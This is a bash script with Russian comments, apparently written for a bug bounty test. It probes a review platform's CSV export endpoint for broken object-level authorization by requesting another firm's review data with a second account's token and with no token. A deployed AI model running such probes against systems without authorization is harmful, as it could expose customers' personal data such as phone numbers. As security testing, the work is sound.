#!/usr/bin/env bash
# step13_download_csv.sh — Шаг 13: read-BOLA на review/download-csv.
#
# Почему это новая ветка: в шагах 2-3 проверялся review/index (чужой firm_id -> 200 + []),
# но НЕ download-csv. Это отдельный action-класс (урок шага 8: проверять ветки, а не эндпоинт).
# Контракт из бандла:
#   cf.get(`review/download-csv?ReviewSearch[firm_id]=<id>&ReviewSearch[servicesRaw]=..`,
#          {headers:{Authorization:...}, responseType:"blob"})
# Impact при утечке: CSV содержит username, rating, message, phone, date_create -> PII.
#
# Только чтение. Своя фирма = 96978 (ACC1), атакующий = ACC2.
# Usage: bash _tools/step13_download_csv.sh -> _session/_tmp/step13_csv.txt
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
OUT="_session/_tmp/step13_csv.txt"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

T1="$MR_ACC1_JWT"; T2="$MR_ACC2_JWT"
OWN_FIRM=96978            # фирма ACC1 (6 отзывов, есть телефон/текст в тестовых)
OTHER_FIRM=97071          # фирма ACC2 (для контроля в обратную сторону)

csv(){ # csv <token> <label> <firm_id> <tag>
  local tag="$4"
  printf -- '  %-44s ' "$2"
  curl -s -m 60 -g -H "Authorization: Bearer $1" -H "$H_BB" \
    "$API/review/download-csv?ReviewSearch%5Bfirm_id%5D=$3&ReviewSearch%5BservicesRaw%5D=" \
    -o "/tmp/csv_$tag.out" -D "/tmp/csv_$tag.hdr" -w 'http=%{http_code} bytes=%{size_download} '
  local ct; ct=$(grep -i '^content-type' "/tmp/csv_$tag.hdr" | tr -d '\r' | head -1)
  local cd; cd=$(grep -i '^content-disposition' "/tmp/csv_$tag.hdr" | tr -d '\r' | head -1)
  { echo "| $ct | $cd"; } | tee -a "$OUT"
  # первые строки содержимого — есть ли данные
  python3 - "$tag" <<'PY' 2>/dev/null | tee -a "$OUT"
import sys
tag = sys.argv[1]
raw = open(f'/tmp/csv_{tag}.out','rb').read()
if not raw:
    print("    (пустой ответ)"); raise SystemExit
txt = raw.decode('utf-8', errors='replace')
if txt.lstrip().startswith('{'):
    print(f"    JSON: {txt[:200]}"); raise SystemExit
lines = [l for l in txt.splitlines() if l.strip()]
print(f"    строк={len(lines)}")
for l in lines[:3]:
    print(f"    | {l[:170]}")
PY
  sleep 1.5
}

log "=== STEP13 DOWNLOAD-CSV BOLA $(date -Is) ==="
log ""
log "### C. КОНТРОЛЬ (свой экспорт)"
csv "$T1" "C1 ACC1 -> своя фирма $OWN_FIRM" "$OWN_FIRM" c1
csv "$T2" "C2 ACC2 -> своя фирма $OTHER_FIRM" "$OTHER_FIRM" c2
log ""
log "### A. АТАКА (чужой firm_id)"
csv "$T2" "A1 ACC2 -> ЧУЖАЯ фирма $OWN_FIRM" "$OWN_FIRM" a1
csv "$T1" "A2 ACC1 -> ЧУЖАЯ фирма $OTHER_FIRM" "$OTHER_FIRM" a2
log ""
log "### B. Без авторизации (граница)"
printf -- '  %-44s ' "B1 без JWT -> $OWN_FIRM"
curl -s -m 40 -g -H "$H_BB" \
  "$API/review/download-csv?ReviewSearch%5Bfirm_id%5D=$OWN_FIRM&ReviewSearch%5BservicesRaw%5D=" \
  -o /tmp/csv_b1.out -w 'http=%{http_code} bytes=%{size_download}\n' | tee -a "$OUT"
head -c 200 /tmp/csv_b1.out | tee -a "$OUT"; echo | tee -a "$OUT"
log ""
log "ИНТЕРПРЕТАЦИЯ:"
log "  A* 200 + CSV с строками чужой фирмы -> read-BOLA, утечка PII (phone)"
log "  A* 403 или 200 + пустой/без строк   -> защищено"
